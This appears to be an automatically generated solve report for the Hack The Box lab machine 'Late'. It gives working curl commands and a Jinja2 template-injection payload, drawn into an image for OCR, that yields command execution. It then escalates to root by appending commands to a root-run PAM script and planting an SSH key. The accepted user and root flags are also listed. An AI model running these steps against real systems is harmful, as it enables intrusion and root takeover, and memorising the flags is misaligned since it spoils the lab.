# Late (HTB machine 463)

- **Difficulty** 41 (Easy), Linux
- **Started** 2026-11-27T06:53:09Z, IP `10.129.227.134`
- **ArTeX task** 108
- **User flag** `51fe15febd2c9570b549683db82c9624` — accepted
- **Root flag** `e26e1613b94d818b566ceecef11010a6` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 92 blobs referencing `10.129.227.134`.
- ArTeX task `108`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Jinja2 Server-Side Template Injection in images.late.htb /scanner → unauthenticated RCE (svc_acc) (finding #209, `ssti`)
  - **high** — svc_acc-writable /usr/local/sbin/ssh-alert.sh executed as root via pam_exec on SSH login → root (finding #210, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.227.134 (HTB "Late", Linux) (finding #209)
- Interface: HTTP/80, nginx 1.14.0 (Ubuntu) → Flask/uWSGI app titled "Image Reader — Convert image to text with Flask" (finding #209)
- Vhost: images.late.htb (selected with a Host: header; no DNS entry required) (finding #209)
- Endpoint: POST /scanner, multipart/form-data, file field name file (finding #209)
- Vulnerable sink: tesseract OCR output → render_template_string(...) (unsandboxed Jinja2) (finding #209)
- Execution context: svc_acc (uid 1000), gid 1000 (finding #209)
- Side channels: Query string request.args.* reachable from inside the template; template exceptions echoed to the client (finding #209)
- Asset: 10.129.227.134 (HTB "Late", Linux; OpenSSH with UsePAM yes). (finding #210)
- Vulnerable object: /usr/local/sbin/ssh-alert.sh (owner svc_acc; writable by svc_acc). (finding #210)
- Trigger: /etc/pam.d/sshd line 58 — session required pam_exec.so /usr/local/sbin/ssh-alert.sh. (finding #210)
- Precondition: SSH login as any PAM-permitted user (e.g. svc_acc), local or remote. (finding #210)
- Not verified: whether other /etc/pam.d/* services reference the same script — only sshd was confirmed. (finding #210)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #209 (critical, `ssti`) — Jinja2 Server-Side Template Injection in images.late.htb /scanner → unauthenticated RCE (svc_acc)**
- **Enumeration / affected scope:** (1) Asset: 10.129.227.134 (HTB "Late", Linux) (2) Interface: HTTP/80, nginx 1.14.0 (Ubuntu) → Flask/uWSGI app titled "Image Reader — Convert image to text with Flask" (3) Vhost: images.late.htb (selected with a Host: header; no DNS entry required) (4) Endpoint: POST /scanner, multipart/form-data, file field name file (5) Vulnerable sink: tesseract OCR output → render_template_string(...) (unsandboxed Jinja2) (6) Execution context: svc_acc (uid 1000), gid 1000 (7) Side channels: Query string request.args.* reachable from inside the template; template exceptions echoed to the client
- **Attack path:** The vhost images.late.htb (served by nginx 1.14.0 on http://10.129.227.134:80, Flask/uWSGI backend) exposes a "Convert image to text" utility at POST /scanner. The handler runs tesseract OCR on the uploaded image and then passes the resulting OCR text straight into jinja2.render_template_string(). Because the OCR output is treated as *template source*, an unauthenticated attacker who draws Jinja2 syntax into a PNG gets server-side template evaluation — and, via Python object traversal, arbitrary command execution as uid=1000(svc_acc).
- **Key reproduction steps:** (1) Confirm the vhost and the form. The site index on port 80 links to http://images.late.htb/; fetching it with the Host header returns the image-reader page whose form is <form action="scanner" method=post enctype=multipart/form-data> with <input type="file" name="file">. (2) Prove template evaluation with an arithmetic payload rendered into a PNG: python3 gen.py '{{7*7}}' t1.png 80 # draws the text with DejaVuSans Bold 80 curl -s --noproxy '*' -H 'Host: images.late.htb' -F 'file=@t1.png' http://10.129.227.134/scanner # -> <p>49 # </p> (3) Confirm the engine ({{ cycler }}) → <p>&lt;class &#39;jinja2.utils.Cycler&#39;&gt;. (4) Work around OCR: underscores are not reproduced reliably by tesseract (abc_def comes out as abc _ def), and the player container has its own tesseract, so the payload must be generated, checked locally, then POSTed. Draw this payload (names are supplied from the query string so OCR never has to read underscores): {{ ( ( ( cycler | attr( request.args.a ) | attr( request.args.b ) )[ request.args.c ] )[ request.args.d ] )( request.args.e ) | attr( request.args.f )( request.args.g ) | attr( request.args.h )() }} (5) Execute a command by POSTing that PNG with the traversal names in the query string: curl -s --noproxy '*' -H 'Host: images.late.htb' \ 'http://10.129.227.134/scanner?a=__init__&b=__globals__&c=__builtins__&d=__import__&e=os&f=popen&g=id&h=read' # -> <p>uid=1000(svc_acc) gid=1000(svc_acc) groups=1000(svc_acc) (6) Read the user flag by changing only g to cat /home/svc_acc/user.txt; echo ---; ls -la /usr/local/bin/; id. Result: <hex omitted> followed by the directory listing and uid=1000(svc_acc). The runnable wrapper used for steps 4–6 is given in the PoC section (runcmd.py).
- **Outcome / measured impact:** Template evaluation: 1 of 1 control payloads ({{7*7}}) evaluated server-side, returning <p>49. Object exposure: 1 of 1 introspection payloads ({{ cycler }}) returned the live class object <class 'jinja2.utils.Cycler'>. Command execution across font/size variants: 3 of 3 tested renderings of the attribute-based payload (DejaVuSans 42, DejaVuSans 34, DejaVuSansMono 34) executed commands and returned uid=1000(svc_acc) gid=1000(svc_acc) groups=1000(svc_acc) — the defense (OCR accuracy on underscores) blocked only the naive payload form: 0 of 6 font/size combinations of the literal-underscore payload ({{ cycler.__init__.__globals__.os.popen(...) }}) survived OCR, because tesseract rendered abc_def as abc _ def, inserting spaces around underscores. Data reach: 1 command chain (cat /home/svc_acc/user.txt; ls -la /usr/local/bin/; cat /usr/local/bin/ssh-alert.sh; id) returned the 32-hex-character user flag plus a full directory listing and the PAM script contents; the directory listing showed uwsgi, flask, pytesseract, pip* and gunicorn entry points, confirming the app stack. Proof basis: executed live against the target by work#2 (steps 49668, 49680, 49720, 49724) via real curl multipart POSTs; no simulator or static inference.

**Finding #210 (high, `privilege_escalation`) — svc_acc-writable /usr/local/sbin/ssh-alert.sh executed as root via pam_exec on SSH login → root**
- **Enumeration / affected scope:** (1) Asset: 10.129.227.134 (HTB "Late", Linux; OpenSSH with UsePAM yes). (2) Vulnerable object: /usr/local/sbin/ssh-alert.sh (owner svc_acc; writable by svc_acc). (3) Trigger: /etc/pam.d/sshd line 58 — session required pam_exec.so /usr/local/sbin/ssh-alert.sh. (4) Precondition: SSH login as any PAM-permitted user (e.g. svc_acc), local or remote. (5) Not verified: whether other /etc/pam.d/* services reference the same script — only sshd was confirmed.
- **Attack path:** /usr/local/sbin/ssh-alert.sh is owned by the unprivileged service account svc_acc (-rwxr-xr-x 1 svc_acc svc_acc) and is invoked as root by pam_exec on every SSH session (/etc/pam.d/sshd:58: session required pam_exec.so /usr/local/sbin/ssh-alert.sh). Any holder of svc_acc can append shell commands to the script; the next SSH login runs them as uid=0(root).
- **Key reproduction steps:** (1) Add /etc/hosts entry 10.129.227.134 images.late.htb (no DNS for HTB vhosts); always use curl --noproxy '*'. (2) Obtain command execution as svc_acc via the SSTI in POST http://images.late.htb/scanner (finding 209; a PNG whose OCR text is a Jinja2 expression is rendered by render_template_string). The runcmd.py helper below wraps this as runcmd.py "<shell command>". (3) Confirm the two facts that make it a privesc: (4) As svc_acc (same channel), append the payload to the end of the script: printf '\nid > /tmp/pam_id.txt 2>&1\ncp /root/root.txt /tmp/r.txt 2>/tmp/cp.err\nchmod 644 /tmp/r.txt /tmp/pam_id.txt 2>/dev/null\n' >> /usr/local/sbin/ssh-alert.sh Verify: ls -la /usr/local/sbin/ssh-alert.sh → 552 bytes; tail -5 shows the three appended lines. (5) Plant an attacker SSH key (the home .ssh is already svc_acc-owned): generate an RSA key, write its public half to /home/svc_acc/.ssh/authorized_keys, chmod 700 /home/svc_acc/.ssh, chmod 600 .../authorized_keys. (6) Log in as svc_acc with that key (paramiko, allow_agent=False, look_for_keys=False). The PAM session hook executes the appended lines as root during session setup. (7) Read the results through the svc_acc channel:
- **Outcome / measured impact:** 1 of 1 PAM hook executions in the successful run ran as root: the payload's own id output, written by the root-run script, was uid=0(root) gid=0(root) groups=0(root). 2 of 2 target files became readable: /root/root.txt → <hex omitted>, and the id dump /tmp/pam_id.txt. 0 privilege checks had to be bypassed: the file was already attacker-writable as svc_acc (original 433 bytes, mode -rwxr-xr-x), so writing needed no elevation; the appended block grew it to 552 bytes. Proof basis: executed live against 10.129.227.134 over the SSTI command channel plus a real paramiko SSH session. Defense that did not help: PermitRootLogin no in sshd_config blocks direct root SSH but not pam_exec, which runs as root inside the *user's* session.

### Privilege escalation

- **Finding #210 (high) — svc_acc-writable /usr/local/sbin/ssh-alert.sh executed as root via pam_exec on SSH login → root:** /usr/local/sbin/ssh-alert.sh is owned by the unprivileged service account svc_acc (-rwxr-xr-x 1 svc_acc svc_acc) and is invoked as root by pam_exec on every SSH session (/etc/pam.d/sshd:58: session required pam_exec.so /usr/local/sbin/ssh-alert.sh). Any holder of svc_acc can append shell commands to the script; the next SSH login runs them as uid=0(root).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 463).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=108` has status `done`, completed `2026-11-27T07:01:34.793221+00:00`.
- Findings recorded for this task: 2 (finding IDs #209, #210).

### Source references

- Queue entry: `notes/queue.json` (id 463, slug `late-463`, state `solved`, retired `true`).
- Task record: `data/tasks/108/` (19 files; task name `HTB Late (10.129.227.134)`).
- Local ARTEX task DB findings: #209, #210.
- Captured transcripts: `data/transcripts/conv-210.jsonl`, `data/transcripts/conv-211.jsonl`, `data/transcripts/exp108-planner.jsonl`, `data/transcripts/exp108-worker-i1397.jsonl`, `data/transcripts/exp108-worker-i1403.jsonl`, `data/transcripts/exp108-worker-i1405.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 92 blobs referencing `10.129.227.134`.
- Historical ARTEX run log: `.work/logs/box-463.log` (main checkout).
